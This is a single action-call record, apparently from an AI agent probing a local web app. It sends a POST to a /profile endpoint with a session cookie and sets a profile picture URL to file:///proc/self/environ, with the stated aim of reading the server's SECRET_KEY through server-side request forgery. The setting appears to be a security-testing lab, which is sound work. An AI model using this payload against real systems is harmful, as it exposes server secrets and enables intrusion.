# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, try file:// protocol to read /proc/self/environ for SECRET_KEY","directly_call_identifier":"ssrf_file_scheme_read_environ","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"first_name=Test\u0026last_name=User\u0026email=test@example.com\u0026profile_picture_url=file:///proc/self/environ","content-type":"application/x-www-form-urlencoded","headers":"Cookie: session=eyJ1c2VybmFtZSI6InRlc3R1c2VyIn0.apTpHw.c7-Gw8_bZzuEJD5ZLl5nZFlEZ8w","https":"auto","method":"POST","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32794/profile"}}
```

